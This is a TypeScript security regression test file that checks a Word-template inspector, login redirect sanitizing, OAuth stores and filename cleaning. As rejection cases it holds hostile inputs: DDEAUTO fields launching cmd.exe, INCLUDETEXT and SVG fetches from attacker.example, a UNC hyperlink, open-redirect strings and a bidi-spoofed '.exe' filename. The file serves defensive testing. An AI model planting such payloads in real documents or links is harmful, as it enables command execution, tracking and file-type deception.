// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Leviora Studio
// Regression tests for security audit round 8 (pure logic & contracts, no database).
import "dotenv/config";
import { after, test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";

const MC = "http://schemas.openxmlformats.org/markup-compatibility/2006";
const V = "urn:schemas-microsoft-com:vml";
const UNK = "urn:orlina-test:unknown";
const SVG = "http://www.w3.org/2000/svg";

async function wordTemplate({
  rels = "",
  body = "",
  contentTypes = "",
  extra = [] as { name: string; data: string }[],
}) {
  const { unzipOffice, zip } = await import("../lib/zip");
  const { wordTemplateFixture } = await import("./word-template-fixture");
  const files = unzipOffice(wordTemplateFixture()).map((file) => {
    let text = file.data.toString("utf8");
    if (file.name === "word/_rels/document.xml.rels") text = text.replace("</Relationships>", rels + "</Relationships>");
    else if (file.name === "word/document.xml") text = text.replace("</w:body>", body + "</w:body>");
    else if (file.name === "[Content_Types].xml" && contentTypes) text = text.replace("</Types>", contentTypes + "</Types>");
    else return file;
    return { ...file, data: Buffer.from(text) };
  });
  return zip([...files, ...extra.map((file) => ({ name: file.name, data: Buffer.from(file.data) }))]);
}

const ACTIVE = /aktive Inhalte|Makros, ActiveX, Add-ins|Ungültige Word-XML-Struktur/;
const begin = `<w:r><w:fldChar w:fldCharType="begin"/></w:r>`;
const separate = `<w:r><w:fldChar w:fldCharType="separate"/></w:r>`;
const end = `<w:r><w:fldChar w:fldCharType="end"/></w:r>`;
const instr = (text: string) => `<w:r><w:instrText xml:space="preserve">${text}</w:instrText></w:r>`;

after(async () => {
  try {
    const { pool } = await import("../lib/db");
    await pool.end();
  } catch {
    // Ignore when DB pool was never initialized.
  }
});

test("ORL-SEC-01: nested OOXML stories, ruby, foreign containers, and malformed field markers cannot mask active fields", async () => {
  const { inspectWordTemplate } = await import("../lib/meetings/word-template");

  // 1. <w:txbxContent> decoy QUOTE inside outer complex field masking DDEAUTO.
  const txbxDecoy = `<w:p>${begin}<w:r><w:pict><v:shape xmlns:v="${V}"><v:textbox><w:txbxContent><w:p>${instr("QUOTE ")}</w:p></w:txbxContent></v:textbox></v:shape></w:pict></w:r>${instr(`DDEAUTO cmd.exe "/c calc"`)}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: txbxDecoy })), ACTIVE);

  // 2. <w:txbxContent> decoy separate flipping outer field separated=true.
  const txbxSep = `<w:p>${begin}<w:r><w:pict><v:shape xmlns:v="${V}"><v:textbox><w:txbxContent><w:p>${separate}</w:p></w:txbxContent></v:textbox></v:shape></w:pict></w:r><w:fldSimple w:instr="QUOTE &quot;DDEAUTO&quot;"/>${instr(" cmd")}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: txbxSep })), ACTIVE);

  // 3. <w:ruby><w:rt> decoy inside outer field.
  const rubyDecoy = `<w:p>${begin}<w:ruby><w:rt><w:r><w:instrText>QUOTE </w:instrText></w:r></w:rt><w:rubyBase><w:r><w:t>x</w:t></w:r></w:rubyBase></w:ruby>${instr(`INCLUDETEXT "https://attacker.example/x"`)}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: rubyDecoy })), ACTIVE);

  // 4. Non-ignorable foreign container inside outer field.
  const foreignDecoy = `<w:p xmlns:u="${UNK}">${begin}<u:wrap>${instr("QUOTE ")}</u:wrap>${instr(`LINK Excel.Sheet.12 "C:\\a"`)}${end}</w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: foreignDecoy })), ACTIVE);

  // 5. Unmatched separate/end, duplicate separate, unclosed begin, and instrText after separate.
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${separate}</w:p>` })), ACTIVE);
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${end}</w:p>` })), ACTIVE);
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("PAGE")}${separate}${separate}${end}</w:p>` })), ACTIVE);
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("PAGE")}</w:p>` })), ACTIVE);
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("PAGE")}${separate}${instr("EXTRA")}${end}</w:p>` })), ACTIVE);

  // 6. Active field inside a standalone <w:txbxContent> story is rejected.
  const txbxActive = `<w:p><w:r><w:pict><v:shape xmlns:v="${V}"><v:textbox><w:txbxContent><w:p>${begin}${instr(`DDEAUTO cmd.exe "/c calc"`)}${end}</w:p></w:txbxContent></v:textbox></v:shape></w:pict></w:r></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: txbxActive })), ACTIVE);

  // 7. Benign standalone <w:txbxContent> containing a passive PAGE field stays allowed.
  const txbxBenign = `<w:p><w:r><w:pict><v:shape xmlns:v="${V}"><v:textbox><w:txbxContent><w:p>${begin}${instr(" PAGE ")}${separate}<w:r><w:t>1</w:t></w:r>${end}</w:p></w:txbxContent></v:textbox></v:shape></w:pict></w:r></w:p>`;
  await assert.doesNotReject(async () => inspectWordTemplate(await wordTemplate({ body: txbxBenign })));

  // 8. Ignorable wrapper outside field containing field markup still rejected.
  const ignorableField = `<w:p xmlns:mc="${MC}" xmlns:u="${UNK}" mc:Ignorable="u"><u:box>${begin}${instr("PAGE")}${end}</u:box></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: ignorableField })), ACTIVE);
});

test("ORL-SEC-03: embedded SVG parts and SVG namespace elements are rejected in Word templates", async () => {
  const { inspectWordTemplate } = await import("../lib/meetings/word-template");

  const svgDoc = await wordTemplate({
    contentTypes: `<Override PartName="/word/media/logo.svg" ContentType="image/svg+xml"/>`,
    extra: [
      {
        name: "word/media/logo.svg",
        data: `<?xml version="1.0"?><svg xmlns="${SVG}" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="https://attacker.example/track.png"/></svg>`,
      },
    ],
  });
  await assert.rejects(async () => inspectWordTemplate(svgDoc), ACTIVE);

  const inlineSvg = `<w:p><svg xmlns="${SVG}"><script>alert(1)</script></svg></w:p>`;
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: inlineSvg })), ACTIVE);
});

test("ORL-SEC-15: HYPERLINK field validation requires separator after keyword and a valid target or bookmark", async () => {
  const { inspectWordTemplate } = await import("../lib/meetings/word-template");

  // Backslash immediately after HYPERLINK previously returned tokens.slice(1) === [] and passed.
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("HYPERLINK\\\\attacker\\share\\x")}${end}</w:p>` })), ACTIVE);
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("HYPERLINK\\l \"x\"")}${end}</w:p>` })), ACTIVE);
  // Bare HYPERLINK or dangling \l without value.
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("HYPERLINK")}${end}</w:p>` })), ACTIVE);
  await assert.rejects(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr("HYPERLINK \\l")}${end}</w:p>` })), ACTIVE);
  // Valid web URL and valid internal bookmark remain allowed.
  await assert.doesNotReject(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr(`HYPERLINK "https://example.org/docs" \\o "Info"`)}${separate}<w:r><w:t>Link</w:t></w:r>${end}</w:p>` })));
  await assert.doesNotReject(async () => inspectWordTemplate(await wordTemplate({ body: `<w:p>${begin}${instr(`HYPERLINK \\l "abschnitt_1"`)}${separate}<w:r><w:t>Ref</w:t></w:r>${end}</w:p>` })));
});

test("ORL-SEC-07: OIDC login next parameter is bounded and pending OAuth authorization store is single-use", async () => {
  const { MAX_LOGIN_NEXT_BYTES, sanitizeLoginNext } = await import("../lib/auth/session");
  const { storePendingAuthorization, readPendingAuthorization, consumePendingAuthorization } = await import("../lib/mcp-oauth");

  assert.equal(sanitizeLoginNext("/intern/boards?tab=1"), "/intern/boards?tab=1");
  assert.equal(sanitizeLoginNext(null), "/intern");
  assert.equal(sanitizeLoginNext("https://evil.example/"), "/intern");
  assert.equal(sanitizeLoginNext("//evil.example/"), "/intern");
  assert.equal(sanitizeLoginNext("/\\evil.example/"), "/intern");
  assert.equal(sanitizeLoginNext("/intern\r\nX: y"), "/intern");
  assert.equal(sanitizeLoginNext(`/${"a".repeat(MAX_LOGIN_NEXT_BYTES)}`), "/intern");
  assert.equal(sanitizeLoginNext(`/${"a".repeat(MAX_LOGIN_NEXT_BYTES - 1)}`), `/${"a".repeat(MAX_LOGIN_NEXT_BYTES - 1)}`);

  const payload = {
    response_type: "code" as const,
    client_id: "client-1",
    redirect_uri: "http://127.0.0.1:4321/cb",
    code_challenge: "a".repeat(43),
    code_challenge_method: "S256" as const,
    state: "s".repeat(1500),
    scope: "orlina" as const,
    resource: "https://app.example/api/mcp",
  };
  const nonce = storePendingAuthorization(payload);
  assert.ok(nonce);
  assert.match(nonce, /^[A-Za-z0-9_-]{32,}$/);
  assert.deepEqual(readPendingAuthorization(nonce), payload);
  consumePendingAuthorization(nonce);
  assert.equal(readPendingAuthorization(nonce), null);
});

test("ORL-SEC-21: Unicode bidi override and isolate controls are stripped from text, filenames, and Content-Disposition", async () => {
  const { sanitizeSingleLine, sanitizeMultiLine, stripControlChars } = await import("../lib/text");
  const { displayFileName, contentDisposition } = await import("../lib/attachments");
  const { sanitizeArchiveFilename } = await import("../lib/attachment-organization");

  const poisoned = "rechnung_\u202Efdp.exe\u2066\u2069\u200F\u061C.pdf";
  assert.ok(!/[\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/.test(sanitizeSingleLine(poisoned)));
  assert.ok(!/[\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/.test(sanitizeMultiLine(`Zeile 1\n${poisoned}`)));
  assert.ok(!/[\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/.test(stripControlChars(poisoned)));
  assert.ok(!/[\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/.test(displayFileName(poisoned)));
  assert.ok(!/[\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/.test(sanitizeArchiveFilename(poisoned)));
  const cd = contentDisposition(poisoned, "attachment");
  assert.ok(!cd.includes("%E2%80%AE"), `expected RLO stripped from Content-Disposition: ${cd}`);
  assert.ok(!cd.includes("%E2%81%A6"), `expected LRI stripped from Content-Disposition: ${cd}`);
});

test("ORL-SEC-27: portal costs validation caps total requested amount below PostgreSQL int4 overflow", async () => {
  const { emptyDraft, stepIssues, MAX_ITEM_CENTS, MAX_TOTAL_CENTS } = await import("../lib/application-portal/model");
  assert.ok(MAX_TOTAL_CENTS <= 2_147_483_647);

  const overCap = emptyDraft();
  overCap.items = Array.from({ length: 22 }, (_, i) => ({
    id: `p${i + 1}`,
    label: `Posten ${i + 1}`,
    amountCents: MAX_ITEM_CENTS, // 22 * 100_000_000 = 2_200_000_000 > int4 max
    invoice: false,
    productName: "",
    productUrl: "",
    offers: [],
    offerReason: "",
  }));
  const ctx = { hasStudentCard: true, locationValid: true, thresholdCents: 10000 };
  const issues = stepIssues(overCap, ctx).costs;
  assert.ok(issues.some((m) => m.includes("Gesamtsumme")), `expected total cap error, got: ${issues.join("; ")}`);

  const atCap = emptyDraft();
  atCap.items = Array.from({ length: 20 }, (_, i) => ({
    id: `p${i + 1}`,
    label: `Posten ${i + 1}`,
    amountCents: MAX_ITEM_CENTS, // 20 * 100_000_000 = 2_000_000_000 === MAX_TOTAL_CENTS
    invoice: false,
    productName: "",
    productUrl: "",
    offers: [],
    offerReason: "",
  }));
  assert.deepEqual(stepIssues(atCap, ctx).costs, []);
});

test("ORL-SEC-29, ORL-SEC-05, ORL-SEC-11, ORL-SEC-16, ORL-SEC-28: OAuth DCR bounds, OpenAPI parity, and Round 8 migration invariants", async () => {
  const { registrationSchema } = await import("../lib/mcp-oauth");
  const { openApiV1Spec } = await import("../lib/openapi-v1");
  const { openApiPublicSpec } = await import("../lib/openapi-public");

  // DCR array bounds.
  const tooManyGrants = registrationSchema.safeParse({
    redirect_uris: ["http://127.0.0.1:4321/cb"],
    grant_types: Array.from({ length: 11 }, () => "authorization_code"),
  });
  assert.equal(tooManyGrants.success, false);
  const tooManyResponses = registrationSchema.safeParse({
    redirect_uris: ["http://127.0.0.1:4321/cb"],
    response_types: Array.from({ length: 11 }, () => "code"),
  });
  assert.equal(tooManyResponses.success, false);

  // OpenAPI v1 checks.
  const dlContent = openApiV1Spec.paths["/api/v1/cards/{id}/attachments/{attachmentId}"].get.responses[200].content;
  assert.ok("application/octet-stream" in dlContent);
  assert.match(openApiV1Spec.components.schemas.CardWrite.properties.meeting.description, /Antragsboards/);
  assert.match(openApiV1Spec.components.schemas.BoardDetail.properties.visibleFields.description, /event_date/);
  assert.match(openApiV1Spec.paths["/api/v1/cards/{id}/activity"].get.description, /omitted/);

  // OpenAPI public checks.
  const pubAppResponses = openApiPublicSpec.paths["/api/public/v1/applications"].post.responses;
  assert.ok("503" in pubAppResponses);
  assert.equal(pubAppResponses["404"].content["application/json"].schema.$ref, "#/components/schemas/ValidationError");
  assert.equal(pubAppResponses["413"].content["application/json"].schema.$ref, "#/components/schemas/ValidationError");
  assert.match(openApiPublicSpec.components.schemas.PublicApplicationRequest.properties.annex_a.description, /400/);
  assert.match(openApiPublicSpec.components.schemas.PublicApplicationRequest.properties.annex_b.description, /400/);

  // Migration 0143 & schema invariants.
  const migration = readFileSync("drizzle/0143_security_round8.sql", "utf8");
  assert.match(migration, /meeting_topics_miscellaneous_check/);
  assert.match(migration, /and not confidential/i);
  assert.match(migration, /ON archive_access FOR EACH ROW EXECUTE FUNCTION enforce_trash_parent\('group'\)/);
  assert.match(migration, /IF row_data->>'group_id' IS NOT NULL THEN/);
});
